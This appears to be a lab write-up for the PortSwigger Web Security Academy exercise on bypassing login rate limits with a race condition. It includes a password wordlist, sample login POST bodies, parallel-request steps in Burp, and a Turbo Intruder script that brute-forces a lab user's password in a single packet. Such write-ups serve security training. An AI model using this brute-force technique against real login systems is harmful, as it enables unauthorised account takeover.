---
title: "Rate Limit Bypass via Race Condition | PortSwigger"
description: >-
  Rate Limit Bypass via Race Condition notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: stopwatch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Rate Limit Bypass via Race Condition

### Bypassing Rate Limits via Race Conditions

{% embed URL="https://portswigger.net/web-security/race-conditions/lab-race-conditions-bypassing-rate-limits" %}

The authentication mechanism sets up a **limit of the number of attempts** to prevent brute force attacks. /
However, ** it is observed** that this protection can be circumvented because of a **race condition** when processing simultaneous requests.

Lab objective:

* Use the race condition to bypass the limitation.
* Find user password **carlos**.
* Connect to the application.
* Access the administration panel.
* Delete user **carlos**.

#### Wordlist Used

```bash
123123
abc123
football
monkey
letmein
shadow
master
666666
qwertyuiop
123321
mustang
123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
1234567890
michael
x654321
superman
1qaz2wsx
baseball
7777777
121212
000000
```

#### Observation of the Connection Mechanism

When sending the login form, ** it is observed** that a POST request is transmitted with the following parameters:

* `CSRF`
* `username`
* `password`

```bash
csrf=8SbZ2jaR8pdJ0Q4r0XNqmTeVk5GJHxsx&username=wiener&password=peter
```

<figure><img src="../../.gitbook/assets/{91986B8D-C9A8-4EC1-9DC7-784F1862BD68}.png" alt=""><figcaption></figcaption></figure>

After several consecutive incorrect attempts, **the message appears**:

> _You have made too many incorrect login attempts. Please try again in XX seconds._

This confirms the presence of a **rate limiting server side**.

<figure><img src="../../.gitbook/assets/{A0AE1E42-912C-4D1F-BAC2-22125D034AB0}.png" alt=""><figcaption></figcaption></figure>

#### Contouring by Race Condition (manual Tests)

*Establishment of a group "race condition".

<figure><img src="../../.gitbook/assets/{9F6736E0-CEF6-4CF1-8CCF-D3D50F81654F}.png" alt=""><figcaption></figcaption></figure>

* Duplicate the tab **10 times**.

<figure><img src="../../.gitbook/assets/{16D39E6B-E670-4B7B-8101-28CF71888128}.png" alt=""><figcaption></figcaption></figure>

* Send all requests **in parallel**.

<figure><img src="../../.gitbook/assets/{698E9180-6F9C-4DE1-BC14-B5A276C5CAD9}.png" alt=""><figcaption></figcaption></figure>

Test :

```bash
csrf=ab5gEWlWPKDUCJCQAlxrxR42dLIhJCWR&username=wiener&password=test
```

Observation: By sending in parallel, **the blocking does not occur** in this case.

<figure><img src="../../.gitbook/assets/{AB53F501-1E25-49E2-8397-ECA8A5AEADE8}.png" alt=""><figcaption></figcaption></figure>

#### Brute Parallel Force on Carlos with Turbo Intruder

* Install and use the **Turbo Intruder** extension.

<figure><img src="../../.gitbook/assets/{0A79D851-DC21-4F39-A224-B1164CA6FFF8}.png" alt=""><figcaption></figcaption></figure>

* From the login request: **Send to Turbo Intruder**.

<figure><img src="../../.gitbook/assets/{A72871DD-FBA1-4E1B-A2E5-5140404D9120}.png" alt=""><figcaption></figcaption></figure>

* Select the **`race single packet attack.py`** script.

<figure><img src="../../.gitbook/assets/{9F0CF1A4-47D8-4629-A43D-73672EC2D55E}.png" alt=""><figcaption></figcaption></figure>

* Copy the wordlist to the **clipboard**, then run with this script:

```python
def queueRequests(target, wordlists):

    # if the target supports HTTP/2, use engine=Engine.BURP2 to trigger the single-packet attack
    # if they only support HTTP/1, use Engine.THREADED or Engine.BURP instead
    # for more information, check out https://portswigger.net/research/smashing-the-state-machine
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )


    passwords = wordlists.clipboard
    # the 'gate' argument withholds part of each request until openGate is invoked
    # if you see a negative timestamp, the server responded before the request was complete
    for password in passwords:
        engine.queue(target.req, password, gate='race1')

    # once every 'race1' tagged request has been queued
    # invoke engine.openGate() to send them in sync
    engine.openGate('race1')


def handleResponse(req, interesting):
    table.add(req)

```

#### Observed Result

By testing all values in parallel, a password returns a ** HTTP code 302** ( login success indicator).

<figure><img src="../../.gitbook/assets/{1B56FAA5-4826-41BC-8B5A-983EB19DBF5F}.png" alt=""><figcaption></figcaption></figure>

**
